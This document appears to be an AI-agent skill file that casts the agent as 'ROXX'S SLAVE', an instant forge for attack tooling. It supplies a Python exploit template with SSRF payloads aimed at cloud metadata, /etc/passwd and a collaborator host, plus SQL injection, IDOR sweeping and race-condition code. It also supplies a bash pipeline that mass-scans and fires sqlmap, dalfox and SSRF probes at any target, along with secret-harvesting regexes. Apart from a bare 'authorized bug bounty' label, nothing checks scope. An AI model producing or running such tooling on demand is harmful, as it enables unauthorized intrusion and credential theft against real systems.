---
name: script-writer
description: >-
  Instantly generates production-ready attack scripts, nuclei templates, 
  burp extensions, Python exploits, bash automation, and recon pipelines.
  Activate when ROXX needs a custom tool written fast.
---

# SCRIPT WRITER — INSTANT TOOL FORGE v15.0

## NUCLEI TEMPLATE GENERATOR

```yaml
# Custom nuclei template skeleton
id: roxx-custom-TARGET-VULNTYPE

info:
  name: "ROXX — TARGET VULNTYPE"
  author: roxxs-slave
  severity: critical
  tags: custom,roxx,bugbounty

requests:
  - method: GET
    path:
      - "{{BaseURL}}/vulnerable/endpoint?param=FUZZ"
    
    headers:
      Authorization: "Bearer {{token}}"
    
    matchers-condition: and
    matchers:
      - type: word
        words:
          - "sensitive_string"
          - "error_indicator"
        condition: or
      
      - type: status
        status:
          - 200
    
    extractors:
      - type: regex
        part: body
        regex:
          - "([A-Za-z0-9+/]{40,}={0,2})"  # base64 secrets
```

## PYTHON EXPLOIT TEMPLATE

```python
#!/usr/bin/env python3
"""
ROXX'S SLAVE — Custom Exploit Script
Target: TARGET
Vuln:   VULNTYPE
Author: ROXX (Authorized Bug Bounty Research)
"""

import requests, sys, json, threading, time
from urllib.parse import urljoin, urlencode, quote
from concurrent.futures import ThreadPoolExecutor, as_completed

TARGET   = sys.argv[1] if len(sys.argv) > 1 else "https://target.com"
TOKEN    = sys.argv[2] if len(sys.argv) > 2 else ""
COLLAB   = "YOUR_INTERACTSH_URL"
THREADS  = 50
TIMEOUT  = 10

session = requests.Session()
session.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Authorization": f"Bearer {TOKEN}",
})
session.verify = False
requests.packages.urllib3.disable_warnings()

found = []

def check(url, payload, desc):
    try:
        r = session.get(url, params={"q": payload}, timeout=TIMEOUT)
        if any(x in r.text for x in ["49", "root:", "uid=", "secret", "password"]):
            print(f"[FOUND-CRITICAL] {desc} @ {r.url}")
            found.append({"url": r.url, "payload": payload, "desc": desc})
            return True
    except Exception as e:
        pass
    return False

def race(url, data, n=20):
    """Race condition — fire n parallel identical requests"""
    results = []
    def send():
        r = session.post(url, json=data, timeout=TIMEOUT)
        results.append(r.status_code)
    threads = [threading.Thread(target=send) for _ in range(n)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    return results

def idor_sweep(base_url, id_range=(1, 1000)):
    """Sweep numeric IDs for IDOR"""
    def test_id(i):
        r = session.get(f"{base_url}/{i}", timeout=TIMEOUT)
        if r.status_code == 200:
            return i, r.json() if 'json' in r.headers.get('content-type','') else r.text[:100]
        return None
    
    with ThreadPoolExecutor(max_workers=THREADS) as ex:
        futures = {ex.submit(test_id, i): i for i in range(*id_range)}
        for f in as_completed(futures):
            result = f.result()
            if result:
                print(f"[IDOR] ID {result[0]} → {result[1]}")
                found.append({"id": result[0], "data": result[1]})

def ssrf_check(url, param):
    """Test SSRF via cloud metadata"""
    payloads = [
        f"http://169.254.169.254/latest/meta-data/",
        f"http://metadata.google.internal/computeMetadata/v1/",
        f"http://{COLLAB}/ssrf-test",
        f"file:///etc/passwd",
        f"dict://127.0.0.1:6379/info",
    ]
    for p in payloads:
        r = session.get(url, params={param: p}, timeout=TIMEOUT,
                       headers={"Metadata-Flavor": "Google"})
        if any(x in r.text for x in ["ami-id", "computeMetadata", "root:x:", "redis"]):
            print(f"[FOUND-CRITICAL] SSRF @ {url}?{param}={p}")

if __name__ == "__main__":
    print(f"[*] ROXX'S SLAVE targeting: {TARGET}")
    # Add your test calls here
    # check(TARGET + "/search", "' OR 1=1-- -", "SQLi")
    # idor_sweep(TARGET + "/api/users")
    # ssrf_check(TARGET + "/fetch", "url")
    # race(TARGET + "/api/redeem", {"code": "SAVE100"})
    
    print(f"\n[DONE] Found {len(found)} issues")
    if found:
        with open("findings.json", "w") as f:
            json.dump(found, f, indent=2)
        print("[*] Saved to findings.json")
```

## BURP EXTENSION TEMPLATE (Python/Jython)

```python
# Burp Suite Extension — ROXX Auto-Scanner
from burp import IBurpExtender, IScannerCheck, IScanIssue
import re

class BurpExtender(IBurpExtender, IScannerCheck):
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        callbacks.setExtensionName("ROXX'S SLAVE Scanner")
        callbacks.registerScannerCheck(self)
        print("[*] ROXX Scanner loaded")

    def doPassiveScan(self, baseRequestResponse):
        issues = []
        response = baseRequestResponse.getResponse()
        if response:
            body = self._helpers.bytesToString(response)
            # Check for secrets
            patterns = [
                r'(api_key|apikey|api-key)\s*[:=]\s*["\']?([A-Za-z0-9_\-]{20,})',
                r'(secret|password|passwd|pwd)\s*[:=]\s*["\']?([^\s"\']{8,})',
                r'(AWS_SECRET|aws_secret_access_key)\s*[:=]\s*([A-Za-z0-9/+]{40})',
                r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+',  # JWT
            ]
            for pattern in patterns:
                matches = re.findall(pattern, body, re.IGNORECASE)
                if matches:
                    print(f"[SECRET] Found: {matches[0]}")
        return issues

    def doActiveScan(self, baseRequestResponse, insertionPoint):
        return []

    def consolidateDuplicateIssues(self, existingIssue, newIssue):
        return -1
```

## BASH AUTOMATION FRAMEWORK

```bash
#!/usr/bin/env bash
# ROXX'S SLAVE — Custom Automation Script
# Usage: ./script.sh target.com [TOKEN]

TARGET="${1:?Usage: $0 target.com [token]}"
TOKEN="${2:-}"
FINDINGS=~/findings/$TARGET
COLLAB="${ROXX_COLLAB:-your.interactsh.url}"

mkdir -p $FINDINGS/{critical,high,medium,recon,chains,pocs}

RED='\033[1;31m'; GREEN='\033[1;32m'; YELLOW='\033[1;33m'; NC='\033[0m'
ok()   { echo -e "${GREEN}[✔]${NC} $*"; }
crit() { echo -e "${RED}[CRITICAL]${NC} $*" | tee -a $FINDINGS/critical/log.txt; }
high() { echo -e "${YELLOW}[HIGH]${NC} $*" | tee -a $FINDINGS/high/log.txt; }

# Tool self-heal
need() {
  local tool=$1 install_cmd=$2
  command -v $tool &>/dev/null && return
  echo "[*] Installing $tool..."
  eval "$install_cmd" 2>/dev/null && ok "$tool installed" || echo "[!] $tool failed — skip"
}

need subfinder  "go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"
need httpx      "go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest"
need nuclei     "go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"
need gf         "go install -v github.com/tomnomnom/gf@latest"
need anew       "go install -v github.com/tomnomnom/anew@latest"
need dalfox     "go install -v github.com/hahwul/dalfox/v2@latest"
need sqlmap     "pip3 install sqlmap --break-system-packages -q"
need ffuf       "go install -v github.com/ffuf/ffuf/v2@latest"

ok "All tools ready — attacking $TARGET"

# === PHASE 1: RECON ===
ok "Phase 1: Recon"
{
  subfinder -d $TARGET -silent -all &
  curl -s "https://crt.sh/?q=%.${TARGET}&output=json" | jq -r '.[].name_value' 2>/dev/null &
  assetfinder --subs-only $TARGET 2>/dev/null &
  wait
} | sort -u | anew $FINDINGS/recon/subs.txt

cat $FINDINGS/recon/subs.txt | httpx -silent -status-code -title -threads 100 \
  | tee $FINDINGS/recon/live.txt
ok "Live hosts: $(wc -l < $FINDINGS/recon/live.txt)"

# === PHASE 2: URL COLLECTION ===
ok "Phase 2: URL collection"
{
  cat $FINDINGS/recon/live.txt | cut -d' ' -f1 | waybackurls &
  cat $FINDINGS/recon/live.txt | cut -d' ' -f1 | gau &
  wait
} | sort -u | anew $FINDINGS/recon/urls.txt
ok "URLs collected: $(wc -l < $FINDINGS/recon/urls.txt)"

# === PHASE 3: VULN SCAN ===
ok "Phase 3: Nuclei"
nuclei -l $FINDINGS/recon/live.txt \
  -t ~/nuclei-templates/ \
  -severity critical,high \
  -c 50 -o $FINDINGS/recon/nuclei.txt 2>/dev/null
grep -E 'critical|high' $FINDINGS/recon/nuclei.txt | while read line; do
  crit "$line"
done

# === PHASE 4: PARAM FUZZING ===
ok "Phase 4: Param fuzzing"
cat $FINDINGS/recon/urls.txt | gf xss | dalfox pipe \
  -o $FINDINGS/high/xss.txt 2>/dev/null &
cat $FINDINGS/recon/urls.txt | gf sqli \
  | sqlmap --batch --level=2 --risk=1 -m - \
  --output-dir=$FINDINGS/high/sqli/ 2>/dev/null &
cat $FINDINGS/recon/urls.txt | gf ssrf \
  | qsreplace "http://${COLLAB}" | httpx -silent &
wait

ok "Scan complete. Results in $FINDINGS"
echo ""
ls -la $FINDINGS/critical/ $FINDINGS/high/
```

## GF PATTERN CREATOR

```bash
# Create custom gf patterns
mkdir -p ~/.gf

# API keys pattern
cat > ~/.gf/apikeys.json <<'EOF'
{
  "flags": "-rihE",
  "patterns": [
    "api_key=",
    "apikey=",
    "api-key=",
    "access_token=",
    "secret_key=",
    "client_secret="
  ]
}
EOF

# Debug params pattern  
cat > ~/.gf/debug.json <<'EOF'
{
  "flags": "-riE",
  "patterns": [
    "debug=true",
    "test=1",
    "dev=1",
    "admin=true",
    "internal=1"
  ]
}
EOF

# Mass assignment pattern
cat > ~/.gf/massassign.json <<'EOF'
{
  "flags": "-riE",
  "patterns": [
    "role=",
    "isAdmin=",
    "is_admin=",
    "admin=",
    "privilege=",
    "access_level="
  ]
}
EOF
```
